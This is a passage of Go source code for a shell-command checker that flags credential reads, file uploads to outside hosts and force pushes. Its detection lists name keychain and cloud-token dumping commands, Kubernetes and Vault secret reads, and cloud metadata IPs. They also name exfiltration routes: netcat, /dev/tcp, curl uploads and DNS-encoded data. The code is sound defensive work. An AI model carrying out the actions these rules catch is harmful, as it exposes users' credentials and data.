	if j.c.Name() == "curl" && shortFlag(j.c, "k") || unverified(t) {
		j.f.unverified = true
	}
}

// ---- credentials ----

func (j *judge) credentialCommands() {
	c := j.c
	t := " " + c.Text() + " "
	hit := false
	switch c.Name() {
	case "security":
		hit = c.Has("dump-keychain", "export", "find-generic-password", "find-internet-password", "find-key")
	case "gh":
		hit = strings.Contains(t, " auth token ") || c.Has("--show-token")
	case "gcloud":
		hit = c.Has("print-access-token", "print-identity-token", "print-refresh-token")
	case "aws":
		hit = c.Has("export-credentials", "get-session-token", "get-secret-value", "get-login-password") || c.Has("--with-decryption")
	case "az":
		hit = c.Has("get-access-token") || strings.Contains(t, " keyvault secret show ")
	case "kubectl", "oc":
		hit = c.Has("get", "describe") && (c.Has("secret", "secrets") || hasPrefix(c, "secret/", "secrets/")) || c.Has("--raw") && c.Has("view")
	case "vault":
		hit = c.Has("read") || strings.Contains(t, " kv get ") || strings.Contains(t, " token ")
	case "op":
		hit = c.Has("read", "item", "inject")
	case "pass":
		// "pass" is also a common name for a test helper: pass "step ok".
		hit = c.Has("show") || len(c.Args) == 2 && strings.Contains(c.Args[1].Text, "/") && !strings.Contains(c.Args[1].Text, " ")
	case "secret-tool", "bw", "lpass", "doppler":
		hit = c.Has("lookup", "get", "list", "show", "export", "download", "search")
	case "gpg", "gpg2":
		hit = hasPrefix(c, "--export-secret")
	case "ssh-add":
		hit = c.Has("-L")
	case "env", "printenv", "set", "export":
		// A dump of the environment is only a leak once it goes somewhere.
		hit = len(c.Args) == 1 && anyCmd(j.pipes[c.Pipe], func(p *shell.Command) bool { return p.Stage > c.Stage && sendsInput(p) })
	}
	if reMetadata.MatchString(t) {
		hit = true
	}
	if hit {
		j.f.add(SecretCommand)
	}
}

var reMetadata = regexp.MustCompile(`\b169\.254\.169\.254\b|\bmetadata\.google\.internal\b|\b169\.254\.170\.2\b|\bfd00:ec2::254\b|\b100\.100\.100\.200\b`)

// ---- uploads ----

func isNetcat(n string) bool {
	return n == "nc" || n == "ncat" || n == "netcat" || n == "telnet" || strings.HasPrefix(n, "nc.")
}

// sendsInput reports whether c sends its standard input over the network.
func sendsInput(c *shell.Command) bool {
	n := c.Name()
	if isNetcat(n) || n == "socat" || n == "ssh" {
		return true
	}
	if !isDownload(c) {
		return false
	}
	for i, a := range c.Args {
		if (a.Text == "@-" || strings.HasSuffix(a.Text, "=@-")) || a.Text == "-T" && i+1 < len(c.Args) && c.Args[i+1].Text == "-" || strings.HasPrefix(a.Text, "-") && strings.HasSuffix(a.Text, "@-") {
			return true
		}
	}
	return false
}

// uploads finds a file leaving for any host, allow-listed or not: a file
// sent to a gist or a repository on an approved site is still gone.
func (j *judge) uploads() {
	c := j.c
	n := c.Name()
	hit := false
	switch {
	case n == "curl":
		for i, a := range c.Args {
			next := ""
			if i+1 < len(c.Args) {
				next = c.Args[i+1].Text
			}
			switch t := a.Text; {
			case t == "-T" || t == "--upload-file" || strings.HasPrefix(t, "--upload-file=") || strings.HasPrefix(t, "-T"):
				hit = true
			case t == "-d" || strings.HasPrefix(t, "--data") && !strings.HasPrefix(t, "--data-raw"):
				hit = hit || dataFile(next) || strings.Contains(t, "=@")
			case strings.HasPrefix(t, "-d@"):
				hit = true
			case t == "-F" || t == "--form":
				hit = hit || strings.Contains(next, "=@") || strings.Contains(next, "=<")
			}
		}
	case n == "wget":
		hit = hasPrefix(c, "--post-file", "--body-file")
	case n == "gh":
		t := " " + c.Text() + " "
		hit = strings.Contains(t, " gist create ") || strings.Contains(t, " release upload ")
	case n == "aws" && c.Has("s3"):
		ops := operands(c)
		hit = c.Has("cp", "sync", "mv") && len(ops) > 2 && strings.HasPrefix(ops[len(ops)-1].Text, "s3://") && !strings.HasPrefix(ops[len(ops)-2].Text, "s3://")
	case n == "dig" || n == "nslookup" || n == "host":
		// Data in a DNS name: dig $(...).example.com
		for _, a := range c.Args {
			hit = hit || strings.Contains(a.Text, "$(") && strings.Contains(a.Text, ").")
		}
	}
	if hit && !allLoopback(commandHosts(c, texts(c.Args))) {
		j.f.add(EgressUpload)
		j.f.apps = false
	}
}

func dataFile(s string) bool {
	return strings.HasPrefix(s, "@") && s != "@-" || strings.Contains(s, "=@") || strings.HasPrefix(s, "$(") // the output of a command
}

func allLoopback(hosts []string) bool {
	for _, h := range hosts {
		if !isLoopback(h) {
			return false
		}
	}
	return len(hosts) > 0
}

func (j *judge) gitPush(protected *regexp.Regexp) {
	c := j.c
	if c.Name() != "git" {
		return
	}
	at := slices.IndexFunc(c.Args, func(w shell.Word) bool { return w.Text == "push" })
	if at < 0 {
		return
	}
	push := shell.Command{Args: c.Args[at:]}
	force := shortFlag(&push, "f") || hasPrefix(&push, "--force")
	del := shortFlag(&push, "d") || push.Has("--delete")
	if push.Has("--mirror") {
		j.f.add(BashForcePush)
	}
	for _, r := range operands(&push) {
		if (force || del || strings.HasPrefix(r.Text, "+") || strings.HasPrefix(r.Text, ":")) && protected.MatchString(" "+r.Text+" ") {
			j.f.add(BashForcePush)
		}
	}
}

// ---- what the text rules see ----

// messageFlags carry prose, not actions.
var messageFlags = map[string][]string{
	"git": {"-m", "--message", "-am", "--grep", "-S", "-G"},
	"gh":  {"-b", "--body", "-t", "--title", "-m", "--message", "-n", "--notes", "--subject"},
}

// readers only show or copy the files they are given.
var readers = []string{"cat", "bat", "head", "tail", "less", "more", "sed", "gsed", "cut", "sort", "wc", "diff", "cmp", "ls", "stat", "file", "test", "[", "cp", "ssh", "ssh-copy-id"}

// harmlessSSH reports whether w names an SSH client config or a public key
// that this command reads, which holds no secret. A command that changes
// the config is left to pathRules, which asks. Anything else that names one,
// such as an upload or code in another language, stays a credential access.
func (j *judge) harmlessSSH(w string) bool {
	public := rePublic.MatchString(w)
	if !public && !reSSHPublic.MatchString(w) {
		return false
	}
	if !public && j.makesNames() {
		return false // f=~/.ssh/config; cat ${f%config}x
	}
	p, _ := normal(w, j.c.Dir, j.cwd)
	if j.wrote == nil {
		j.wrote = append([]string{}, j.writes()...)
	}
	if slices.Contains(j.wrote, p) {
		return true
	}
	if j.c.Name() == "ssh" && slices.ContainsFunc(j.c.Redirs, func(r shell.Redir) bool { return strings.Contains(r.Op, "<") }) {
		return false // ssh host < file sends it
	}
	if public && j.line.cutsNames() {
		return false // cat ~/.ssh/x.pub; cat ${_%.pub}
	}
	if anyCmd(j.after(), sendsOut) {
		return false
	}
	if !public && (j.sendsStream() || j.c.Name() == "less" && shortFlag(j.c, "oO")) {
		return false
	}
	reads := j.isSearch() || slices.Contains(readers, j.c.Name())
	if !public {
		return reads || j.readsConfig()
	}
	one := reSSHPublic.MatchString(w) // a name without * and ?
	ok, known := j.keyOK[one]
	if !known {
		switch {
		case !reads:
			ok = j.readsPublic()
		case one:
			// Names kept in a file can be cut later in the line.
			ok = !j.printsNames(false) || j.keepsNames() && !(j.keepsOutput() && j.line.usesNames())
		default:
			ok = j.namesStay()
		}
		if j.keyOK == nil {
			j.keyOK = map[bool]bool{}
		}
		j.keyOK[one] = ok
	}
	return ok
}

// readsPublic reports a command that a public key may be given to. The name
// of the private key is the same without its end, so nothing in the line may
// make a name from what this command prints. Not code in another language,
// for the same reason.
func (j *judge) readsPublic() bool {
	args := texts(j.c.Args[1:])
	switch n := j.c.Name(); n {
	case "ssh-keygen": // prints the comment, not the name
		return slices.ContainsFunc(args, func(a string) bool { return strings.HasPrefix(a, "-") && strings.Contains(a, "l") }) &&
			!slices.ContainsFunc(args, func(a string) bool { return strings.HasPrefix(a, "-") && !reKeygenShows.MatchString(a) }) && j.viewed()
	case "awk", "gawk", "mawk", "nawk":
		return !slices.ContainsFunc(args, reAwkOpens.MatchString) && j.viewed()
	case "git":
		sub, _ := gitSub(j.c)
		return sub == "config" && j.namesStay()
	case "for":
		// Only loops that show the files under the names they have.
		return j.line.loopShows() && !j.line.usesNames() && j.keepsNames()
	default:
		return slices.Contains(publicReaders, n) && j.namesStay()
	}
}

// viewed reports that the later stages only show what this command prints.
func (j *judge) viewed() bool {
	return !anyCmd(j.after(), func(c *shell.Command) bool {
		args := texts(c.Args[1:])
		switch c.Name() {
		case "awk":
			return slices.ContainsFunc(args, reAwkOpens.MatchString)
		case "sed":
			return slices.ContainsFunc(args, func(a string) bool { return !reSedShows.MatchString(a) })
		case "sort", "wc":
			return hasPrefix(c, "--f")
		}
		return !slices.Contains(viewers, c.Name())
	})
}

// keepsNames reports that the later stages leave the names whole that this
// command prints: the private key's name is the public one's, cut.
func (j *judge) keepsNames() bool {
	return !anyCmd(j.after(), func(c *shell.Command) bool {
		args := texts(c.Args[1:])
		switch c.Name() {
		case "cat", "nl", "uniq", "less", "more":
			return false
		case "sort", "wc":
			return hasPrefix(c, "--f")
		case "head", "tail":
			return slices.ContainsFunc(args, func(a string) bool { return strings.HasPrefix(a, "-") && !reLines.MatchString(a) })
		case "grep":
			return shortFlag(c, "o") || hasPrefix(c, "--o")
		case "cut": // the first word is the sum or the whole name
			return !reCutWords.MatchString(strings.Join(args, "|"))
		case "tr": // only spaces and line ends
			return !reTrSpaces.MatchString(strings.Join(args, "|"))
		case "awk":
			return len(args) != 1 || !reAwkWords.MatchString(args[0])
		}
		return true
	})
}

// keepsOutput reports that a stage of this pipeline writes to a file.
func (j *judge) keepsOutput() bool {
	return slices.ContainsFunc(j.pipes[j.c.Pipe], func(c *shell.Command) bool {
		return slices.ContainsFunc(c.Redirs, func(r shell.Redir) bool {
			return strings.Contains(r.Op, ">") && !copiesStream(r) && r.Target.Text != "/dev/null"
		})
	})
}

// printsNames reports a command that may print the names of its files. Some
// do so only for more than one file.
func (j *judge) printsNames(many bool) bool {
	switch j.c.Name() {
	case "cat", "cut", "base64", "tr", "od", "hexdump", "fold", "tac", "nl", "uniq", "comm", "paste", "column", "sort":
		return false
	case "head", "tail":
		return many || shortFlag(j.c, "v") || hasPrefix(j.c, "--v")
	case "grep":
		return many || shortFlag(j.c, "HlLr") || hasPrefix(j.c, "--")
	case "sed":
		return slices.ContainsFunc(texts(j.c.Args[1:]), func(a string) bool { return !rePublic.MatchString(a) && !reSedShows.MatchString(a) })
	}
	return true
}

// namesStay reports that nothing in the line may use what this command
// prints as a name.
func (j *judge) namesStay() bool {
	return !j.line.usesNames() && (!j.printsNames(true) && j.viewed() || j.keepsNames())
}

// keyLine is what a whole line does with names, for the commands that read a
// public key. Each answer is worked out once, as a line can name many keys.
type keyLine struct {
	cutsNames, usesNames, loopShows, plain func() bool
	config                                 func() configLine
}

func newKeyLine(cmd string, cmds []shell.Command) *keyLine {
	// r\ead and "read" are read.
	bare := sync.OnceValue(func() string { return strings.NewReplacer("\\\n", "", `\`, "", `"`, "", "'", "").Replace(cmd) })
	return &keyLine{
		cutsNames: sync.OnceValue(func() bool { return reCutsName.MatchString(cmd) || reCutsName.MatchString(bare()) }),
		config:    sync.OnceValue(func() configLine { return newConfigLine(cmd, cmds) }),
		usesNames: sync.OnceValue(func() bool { return reUsesNames.MatchString(cmd) || reUsesNames.MatchString(bare()) }),
		plain:     sync.OnceValue(func() bool { return plainLine(cmd, cmds) }),
		loopShows: sync.OnceValue(func() bool {
			return !reAssigns.MatchString(cmd) && !slices.ContainsFunc(cmds, func(c shell.Command) bool { return !slices.Contains(loopReaders, c.Name()) })
		}),
	}
}

var (
	publicReaders = []string{"shasum", "sha1sum", "sha256sum", "sha512sum", "md5", "md5sum", "cksum", "b2sum", "base64", "od", "hexdump", "tr", "nl", "uniq", "comm", "paste", "column", "fold", "tac",
		"pbcopy", "xclip", "xsel", "wl-copy"}
	viewers       = []string{"cat", "grep", "head", "tail", "sort", "uniq", "wc", "cut", "awk", "sed", "tr", "column", "less", "more", "pbcopy", "xclip", "xsel", "wl-copy", "shasum", "sha256sum", "md5", "md5sum", "base64"}
	loopReaders   = []string{"", "for", "echo", "cat", "head", "tail", "wc", "ls", "stat", "file", "test", "[", "ssh-keygen", "shasum", "sha256sum", "md5", "md5sum"}
	reKeygenShows = regexp.MustCompile(`^-(?:[lvq]+f?|f|E|lE)$`)
	reAwkOpens    = regexp.MustCompile(`^-(?:[^Fv]|$)|getline|system|ARG[VC]|FILENAME|ENVIRON|PROCINFO|SYMTAB|FUNCTAB|/inet|@|>|[^|]\|[^|]|^\$|^` + "`" + `|\$\((?:[^N]|N[^F])|\$\{`)
	reAwkWords    = regexp.MustCompile(`^\s*\{\s*print(?:\s+\$\d+(?:\s*,\s*\$\d+)*)?\s*;?\s*\}\s*$`)
	reSedShows    = regexp.MustCompile(`^(?:-[nEru]+|[\d,$]*[pdq]|/[^/;]*/[pd]|s/[^/;\n]*/[^/;\n]*/[gpI\d]*|s\|[^|;\n]*\|[^|;\n]*\|[gpI\d]*)$`)
	reLines       = regexp.MustCompile(`^-(?:\d+|n\d*)$`)
	reCutWords    = regexp.MustCompile(`^-d\|?[ :]\|-f\|?\d+$`)
	reTrSpaces    = regexp.MustCompile(`^-[ds]\|(?: |\\n|\[:space:\])+$`)
	// ${f%.pub}, ${f:0:-4}, ${(M)f#x}, and $f:r, $f[1,-5] and *.pub(:r) in zsh.
	reCutsName  = regexp.MustCompile(`\$\{(?:[^\w}]|\w+[^\w}]|_)|\$\w+(?::[A-Za-z&]|\[)|\$_\b|\bIFS\b|\.pub\(|\$\w+\(:`)
	reUsesNames = regexp.MustCompile("[$<>]\\(|`|\\b(?:while|until|read|readarray|mapfile|xargs|parallel|eval|source|exec|find)\\b|(?:^|[;&|\\s])\\.\\s")
	reAssigns   = regexp.MustCompile(`(?:^|[;&|\s])\w+\+?=|\b(?:set|declare|typeset|local|export|printf)\b`)
)

// after returns the later stages of this command's pipeline.
func (j *judge) after() []*shell.Command {
	var out []*shell.Command
	for _, p := range j.pipes[j.c.Pipe] {
		if p.Stage > j.c.Stage {
			out = append(out, p)
		}
	}
	return out
}

// sendsOut reports a command that can pass its input to another machine.
func sendsOut(c *shell.Command) bool {
	return slices.Contains([]string{"curl", "wget", "nc", "ncat", "netcat", "socat", "ssh", "openssl", "telnet", "xargs"}, c.Name()) || c.Has(shell.XArgs)
}

// jqTwoValues and jqOneValue are the jq options that take the next words.
var (
	jqTwoValues = []string{"--arg", "--argjson", "--slurpfile", "--rawfile", "--argfile"}
	jqOneValue  = []string{"--indent", "-L", "--library-path"}
	// ghCommands are gh's own commands that take a jq program. An extension
	// may read -q in its own way.
	ghCommands = []string{"api", "cache", "codespace", "issue", "label", "pr", "release", "repo", "ruleset", "run", "search", "secret", "variable", "workflow"}
)

// jqProgram returns the word of c that is a jq program, or "". Its .key and
// .env are fields of the input. A program can open a file only through import
// or include, so one that holds either word is not returned. (yq is left out,
// because its load() opens files too.)
func jqProgram(c *shell.Command) string {
	var program string
	switch c.Name() {
	case "jq", "gojq", "jaq":
		if c.Has("--from-file") || shortFlag(c, "f") {
			return "" // the program is in a file, and every other word may be one
		}
		for i := 1; i < len(c.Args) && program == ""; i++ {
			switch t := c.Args[i].Text; {
			case slices.Contains(jqTwoValues, t):
				i += 2
			case slices.Contains(jqOneValue, t):
				i++
			case t == shell.XArgs:
				return ""
			case !strings.HasPrefix(t, "-"):
				program = t
			}
		}
	case "gh":
		if len(c.Args) < 2 || !slices.Contains(ghCommands, c.Args[1].Text) {
			return ""
		}
		for i := 2; i < len(c.Args); i++ {
			t := c.Args[i].Text
			if strings.HasPrefix(t, "--jq=") {
				program = t
			} else if (t == "--jq" || t == "-q") && i+1 < len(c.Args) {
				program = c.Args[i+1].Text
			}
		}
	}
	if strings.Contains(program, "import") || strings.Contains(program, "include") {
		return ""
	}
	// The same word may stand elsewhere in the command as a file.
	n := 0
	for _, a := range c.Args {
		if a.Text == program {
			n++
		}
	}
	for _, r := range c.Redirs {
		if r.Target.Text == program {
			n++
		}
	}
	if n != 1 {
		return ""
	}
	return program
}

var searchTools = []string{"grep", "egrep", "fgrep", "rg", "ag", "ack"}

func (j *judge) isSearch() bool { return slices.Contains(searchTools, j.c.Name()) }

// visibleWords returns the arguments and redirect targets of the command,
// without commit messages, search patterns and similar prose.
func (j *judge) visibleWords() []string {
	c := j.c
	name := c.Name()
	flags := messageFlags[name]
	pattern := slices.Contains(searchTools, name) && !c.Has("-e", "-f", "--file", "--regexp", "--files")
	var out []string
	skip := false
	for i, a := range c.Args {
		t := a.Text
		if skip {
			skip = false
			continue
		}
		if t == shell.XArgs {
			continue
		}
		if slices.Contains(flags, t) {
			skip = true
			continue
		}
		if f, _, ok := strings.Cut(t, "="); ok && slices.Contains(flags, f) {
			continue
		}
		if pattern && i > 0 && !strings.HasPrefix(t, "-") {
			pattern = false
			continue
		}
		if slices.Contains(searchTools, name) && (t == "-e" || t == "--regexp") {
			skip = true
			continue
		}
		out = append(out, t)
	}
	for _, r := range c.Redirs {
		out = append(out, r.Target.Text)
	}
	for _, a := range c.Assign {
		if n, _, _ := strings.Cut(a, "="); strings.HasSuffix(strings.ToLower(n), "_proxy") { // HTTPS_PROXY=http://...
			out = append(out, a)
		}
	}
	return out
}

// commandHosts lists the network hosts a command names.
func commandHosts(c *shell.Command, words []string) []string {
	n := c.Name()
	text := strings.Join(words, " ")
	if len(words) > 0 && slices.Contains([]string{"ssh", "scp", "sftp", "rsync"}, n) {
		// sshHosts knows which word is a host, so that notes.md is not one.
		text = strings.Join(words[1:], "\n")
	}
	out := textHosts(text)
	add := func(hs ...string) {
		for _, h := range hs {
			if h != "" && !strings.ContainsAny(h, "$/ *\x00") {
				out = addHosts(out, h)
			}
		}
	}
	all := func(hs []string) {
		for _, h := range hs {
			out = appendUnique(out, h)
		}
	}
	if isInterpreter(n) {
		all(codeHosts(strings.Join(words, "\n") + "\n" + c.Input))
	}
	if urlTools[n] {
		for _, w := range words {
			all(urlWordHosts(w))
		}
	}
	all(proxyHosts(words))
	all(carriedHosts(c))
	if n == "git" {
		all(gitHosts(c))
	}
	ops := texts(operands(c))
	switch {
	case n == "curl" || n == "wget" || n == "wget2" || n == "curlie":
		if n == "curlie" {
			n = "curl"
		}
		args := texts(c.Args[1:])
		if i := slices.Index(args, shell.XArgs); i >= 0 {
			args = args[:i]
		}
		all(downloadHosts(n, args))
		all(inputHosts(n, args, c.Input))
	case slices.Contains([]string{"http", "https", "xh", "xhs", "httpie", "aria2c", "axel", "lynx", "w3m", "links", "elinks", "ftp", "lftp", "yt-dlp", "iwr", "irm", "invoke-webrequest", "invoke-restmethod"}, n):
		all(firstAddress(ops))
	case n == "ssh" || n == "sftp" || n == "scp" || n == "rsync" || n == "git" && slices.ContainsFunc(ops, func(s string) bool {
		return s == "clone" || s == "push" || s == "fetch" || s == "pull" || s == "remote" || s == "submodule" || s == "ls-remote" || s == "archive"
	}):
		if n == "ssh" || n == "sftp" || n == "scp" {
			all(sshHosts(n, texts(c.Args[1:])))
		}
		if n == "ssh" {
			break // the rest is a command for the other side
		}
		for _, o := range ops {
			if m := reRemote.FindStringSubmatch(o); m != nil && !strings.Contains(o, "://") {
				add(m[1])
			}
		}
	case n == "mosh" || n == "autossh" || n == "sshfs":
		if n == "sshfs" {
			for _, o := range ops {
				if m := reRemote.FindStringSubmatch(o); m != nil {
					add(m[1])
				}
			}
			break
		}
		all(sshHosts("ssh", texts(c.Args[1:])))
	case isNetcat(n):
		all(netcatHosts(texts(c.Args[1:])))
	case n == "socat" || n == "openssl":
		for i, a := range c.Args {
			if m := reSocat.FindStringSubmatch(a.Text); m != nil && !strings.Contains(strings.ToLower(m[1]), "listen") && !strings.Contains(strings.ToLower(m[1]), "recv") {
				add(m[2])
			}
			if n != "openssl" {
				continue
			}
			if f := strings.TrimPrefix(a.Text, "--"); (f == "-connect" || f == "-host" || f == "connect" || f == "host") && i+1 < len(c.Args) {
				add(c.Args[i+1].Text)
			}
			if c.Has("s_client", "s_time") && reHostPort.MatchString(a.Text) {
				add(a.Text)
			}
		}
	}
	for _, r := range c.Redirs {
		if p := strings.Split(r.Target.Text, "/"); len(p) > 3 && p[1] == "dev" && (p[2] == "tcp" || p[2] == "udp") {
			add(p[3])
		}
	}
	return out
}

// HostsInCommand are the hosts that a command names, also one without a dot.
func HostsInCommand(s string) []string {
	out := textHosts(s)
	cmds, _ := shell.ParseLong(s)
	for i := range cmds {
		out = addHosts(out, commandHosts(&cmds[i], texts(cmds[i].Args))...)
	}
	return out
}

// textHosts finds hosts by pattern, wherever they are in s.
func textHosts(s string) []string {
	out := urlTextHosts(s)
	for i, re := range []*regexp.Regexp{reSSHHost, reNetcatHost} {
		// Looking for a word first spares most text a slow search.
		if !slices.ContainsFunc([][]string{{"ssh", "scp", "sftp", "rsync"}, {"nc", "netcat", "telnet"}}[i], func(w string) bool { return strings.Contains(s, w) }) {
			continue
		}
		for _, m := range re.FindAllStringSubmatch(s, -1) {
			out = addHosts(out, m[1])
		}
	}
	return out
}
